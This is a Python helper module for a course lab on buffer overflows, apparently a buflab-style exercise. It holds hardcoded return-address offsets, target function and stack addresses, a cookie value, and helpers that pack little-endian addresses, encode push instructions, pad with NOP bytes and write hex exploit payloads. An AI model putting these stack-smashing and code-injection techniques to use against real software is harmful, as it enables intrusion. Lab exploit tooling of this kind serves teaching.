"""Shared byte helpers for the individual lab05 payload builders."""

from __future__ import annotations

import pathlib
import struct

DEFAULT_COOKIE = 0x6A64D17E
OFFSET_TO_RETURN = 107
OFFSET_TO_SAVED_EBP = 103
NITRO_OFFSET_TO_RETURN = 739
NITRO_OFFSET_TO_SAVED_EBP = 735

SMOKE = 0x080493D5
FIZZ = 0x08049402
BANG = 0x08049453
RUMBLE = 0x08049514
TEST_RETURN = 0x08049584
TESTN_RETURN = 0x080495FE
GLOBAL_VALUE = 0x0804D1A8
NORMAL_BUFFER = 0x55683359
NORMAL_CALLER_EBP = 0x556833E0
NITRO_TARGET = 0x55683140


def parse_integer(value: str) -> int:
    try:
        return int(value, 0)
    except ValueError:
        return int(value, 16)


def little_endian(value: int) -> bytes:
    return struct.pack("<I", value & 0xFFFFFFFF)


def as_hex(data: bytes) -> str:
    return " ".join(f"{byte:02x}" for byte in data)


def push(value: int) -> bytes:
    return b"\x68" + little_endian(value)


def fill_to(data: bytes, size: int, byte: int = 0x90) -> bytes:
    if len(data) > size:
        raise ValueError(f"payload is {len(data)} bytes, expected at most {size}")
    return data + bytes([byte]) * (size - len(data))


def write_hex(output: pathlib.Path, data: bytes) -> None:
    output.parent.mkdir(parents=True, exist_ok=True)
    output.write_text(as_hex(data) + "\n", encoding="ascii")
